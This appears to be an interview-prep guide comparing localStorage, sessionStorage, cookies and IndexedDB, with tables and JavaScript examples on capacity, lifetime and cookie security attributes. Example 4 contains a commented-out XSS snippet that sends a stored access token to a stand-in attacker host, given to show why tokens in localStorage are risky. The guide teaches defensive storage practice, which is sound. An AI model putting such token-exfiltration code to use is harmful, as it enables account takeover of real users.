# Question 41: Browser Storage: `localStorage`, `sessionStorage`, and Cookies

## 1. Interview Question

Compare `localStorage`, `sessionStorage`, and cookies. How long does data last, who can access it, how much can be stored, and which should you use for authentication tokens?

## 2. Short Interview Answer

**`localStorage`** stores string key/value pairs **per origin**, persists **until explicitly cleared**, holds about **5 MB**, is accessible only from JavaScript, and is **never sent to the server** automatically. **`sessionStorage`** has the same API but is scoped to a **single tab** and is cleared when the tab closes. **Cookies** are small (about **4 KB** each), have configurable expiration, and are **sent automatically with every matching HTTP request**, which makes them suitable for server sessions. Cookies can be marked **`HttpOnly`** (not readable by JavaScript, protecting against XSS token theft), **`Secure`** (HTTPS only), and **`SameSite`** (limits cross-site sending, protecting against CSRF). Web Storage APIs are **synchronous** and store **only strings** (use `JSON.stringify`/`JSON.parse`). For authentication, the common recommendation is an **`HttpOnly; Secure; SameSite` cookie**, because any token in `localStorage` can be stolen by an XSS attack. For large or structured data, use **IndexedDB**.

## 3. Detailed Explanation

### Comparison

| | `localStorage` | `sessionStorage` | Cookies | IndexedDB |
|---|---|---|---|---|
| Capacity | ~5 MB per origin | ~5 MB per origin | ~4 KB per cookie | Large (quota-based) |
| Lifetime | Until cleared | Until tab closes | `Expires`/`Max-Age`, or session | Until cleared |
| Scope | Origin, all tabs | Origin + tab | Domain/path (+ `SameSite`) | Origin |
| Sent to server | No | No | Yes, every matching request | No |
| JS access | Yes | Yes | Yes, unless `HttpOnly` | Yes |
| API | Sync, strings | Sync, strings | `document.cookie` string / Cookie Store API | Async, structured data |
| Cross-tab change events | `storage` event | No | No | No (use BroadcastChannel) |

### Cookie attributes

| Attribute | Purpose |
|---|---|
| `Expires` / `Max-Age` | Persistence; without them, a session cookie |
| `Domain` / `Path` | Which URLs receive the cookie |
| `Secure` | Only sent over HTTPS |
| `HttpOnly` | Not accessible from JavaScript |
| `SameSite=Strict` / `Lax` / `None` | Controls sending on cross-site requests (`None` requires `Secure`) |

### Where to keep what

```mermaid
flowchart TD
    Q1{"Must the server receive it<br/>on every request?"}
    Q1 -->|"yes (session / auth)"| C["Cookie<br/>HttpOnly; Secure; SameSite"]
    Q1 -->|"no"| Q2{"Large or structured<br/>data / offline?"}
    Q2 -->|"yes"| IDB["IndexedDB"]
    Q2 -->|"no"| Q3{"Should it survive<br/>closing the tab?"}
    Q3 -->|"yes"| LS["localStorage<br/>(preferences, non-sensitive)"]
    Q3 -->|"no"| SS["sessionStorage<br/>(per-tab draft state)"]

    classDef q fill:#fde68a,stroke:#b45309,color:#000
    classDef a fill:#bbf7d0,stroke:#15803d,color:#000
    class Q1,Q2,Q3 q
    class C,IDB,LS,SS a
```

## 4. Code Examples

### Example 1: Storing objects in `localStorage`

```javascript
const preferences = { theme: "dark", fontSize: 16 };

localStorage.setItem("preferences", preferences);         // ❌ stored as "[object Object]"
console.log(localStorage.getItem("preferences"));         // "[object Object]"

localStorage.setItem("preferences", JSON.stringify(preferences)); // ✅
const loaded = JSON.parse(localStorage.getItem("preferences"));
console.log(loaded.theme);                                 // "dark"

localStorage.setItem("count", 5);
console.log(typeof localStorage.getItem("count"));        // "string"
```

**Explanation:** Web Storage converts values to strings. Serialize with JSON and convert numbers back explicitly.

### Example 2: A safe storage wrapper

```javascript
function createStore(storage, namespace) {
  const key = (name) => `${namespace}:${name}`;

  return {
    get(name, fallback = null) {
      try {
        const raw = storage.getItem(key(name));
        return raw === null ? fallback : JSON.parse(raw);
      } catch {
        return fallback; // corrupted JSON or storage unavailable
      }
    },
    set(name, value) {
      try {
        storage.setItem(key(name), JSON.stringify(value));
        return true;
      } catch (error) {
        console.warn("Storage failed:", error.name); // e.g. QuotaExceededError
        return false;
      }
    },
    remove(name) {
      storage.removeItem(key(name));
    },
  };
}

// const settings = createStore(localStorage, "myapp");
// settings.set("theme", "dark");
// settings.get("theme", "light"); // "dark"
```

**Explanation:** storage can throw (quota exceeded, disabled storage, some private modes) and stored JSON can be corrupted or changed by users. Wrapping access centralizes error handling and namespacing.

### Example 3: Setting cookies from JavaScript vs the server

```javascript
// Client-side (cannot set HttpOnly):
document.cookie = `theme=dark; Max-Age=${60 * 60 * 24 * 365}; Path=/; Secure; SameSite=Lax`;

// Reading cookies: one string to parse
const cookies = Object.fromEntries(
  document.cookie.split("; ").filter(Boolean).map((pair) => {
    const index = pair.indexOf("=");
    return [pair.slice(0, index), decodeURIComponent(pair.slice(index + 1))];
  })
);
console.log(cookies.theme); // "dark"

// Server-side (Node.js/Express) for an auth session:
// res.cookie("session", sessionId, {
//   httpOnly: true, secure: true, sameSite: "lax", maxAge: 1000 * 60 * 60 * 8,
// });
```

**Explanation:** assigning to `document.cookie` adds or updates **one** cookie; it does not overwrite all cookies. Authentication cookies should be set by the server with `HttpOnly` so scripts (including injected malicious scripts) cannot read them.

### Example 4: Why tokens in `localStorage` are risky

```javascript
// If an attacker manages to inject a script (XSS), it can do this:
// fetch("https://attacker.example/steal", {
//   method: "POST",
//   body: localStorage.getItem("accessToken"),
// });
//
// An HttpOnly cookie cannot be read by this script.
// (XSS is still serious: the script can make requests as the user while the page is open,
// so preventing XSS remains essential.)
```

**Explanation:** `localStorage` offers no protection against XSS. `HttpOnly` cookies limit the damage by preventing token theft, while `SameSite` and CSRF tokens protect against cross-site request forgery.

### Example 5: Syncing state across tabs

```javascript
window.addEventListener("storage", (event) => {
  if (event.key === "myapp:theme") {
    document.documentElement.dataset.theme = JSON.parse(event.newValue);
  }
  if (event.key === "myapp:logout") {
    window.location.assign("/login"); // log out in every open tab
  }
});
```

**Explanation:** the `storage` event fires in **other** tabs of the same origin when `localStorage` changes (not in the tab that made the change). This enables cross-tab logout and theme sync.

## 5. Real-World Use Cases

- **`localStorage`:** theme, language, dismissed banners, non-sensitive cached data.
- **`sessionStorage`:** multi-step form progress in one tab, scroll position.
- **Cookies:** session IDs, CSRF tokens, server-side A/B test assignment.
- **IndexedDB:** offline-first apps, caching large datasets, files and blobs.

## 6. Common Interview Follow-Up Questions

**Q: Where should a JWT be stored?**
A: Preferably in an `HttpOnly; Secure; SameSite` cookie. If it must be in JavaScript, keep it in memory and use short lifetimes with refresh via an `HttpOnly` cookie.

**Q: Is `sessionStorage` shared between tabs?**
A: No. Each tab has its own (a duplicated tab starts with a copy).

**Q: Is Web Storage synchronous?**
A: Yes, so large reads/writes block the main thread; use IndexedDB for heavy data.

**Q: What does `SameSite=Lax` do?**
A: Cookies are not sent on cross-site subrequests (images, fetch, POST forms), but are sent on top-level navigations with safe methods, such as clicking a link.

## 7. Common Mistakes and Best Practices

- **Mistake:** storing secrets or tokens in `localStorage`.
- **Mistake:** storing objects without `JSON.stringify`.
- **Mistake:** ignoring `QuotaExceededError` and invalid JSON.
- **Mistake:** large cookies that are sent with every request (slower requests).
- **Best practice:** use `HttpOnly; Secure; SameSite` cookies for sessions.
- **Best practice:** treat stored data as untrusted input and validate it.

## 8. Key Takeaways

- `localStorage`: persistent, per origin, about 5 MB, never sent to the server.
- `sessionStorage`: per tab, cleared when the tab closes.
- Cookies: small, sent with requests, can be `HttpOnly`/`Secure`/`SameSite`.
- Store only strings in Web Storage; serialize with JSON.
- Keep auth tokens out of JavaScript-readable storage; use IndexedDB for large data.

## References

- [MDN: Web Storage API](https://developer.mozilla.org/en-US/docs/Web/API/Web_Storage_API)
- [MDN: Using HTTP cookies](https://developer.mozilla.org/en-US/docs/Web/HTTP/Cookies)
- [MDN: IndexedDB API](https://developer.mozilla.org/en-US/docs/Web/API/IndexedDB_API)
- [OWASP: HTML5 Security Cheat Sheet (Local Storage)](https://cheatsheetseries.owasp.org/cheatsheets/HTML5_Security_Cheat_Sheet.html#local-storage)
- [web.dev: SameSite cookies explained](https://web.dev/articles/samesite-cookies-explained)
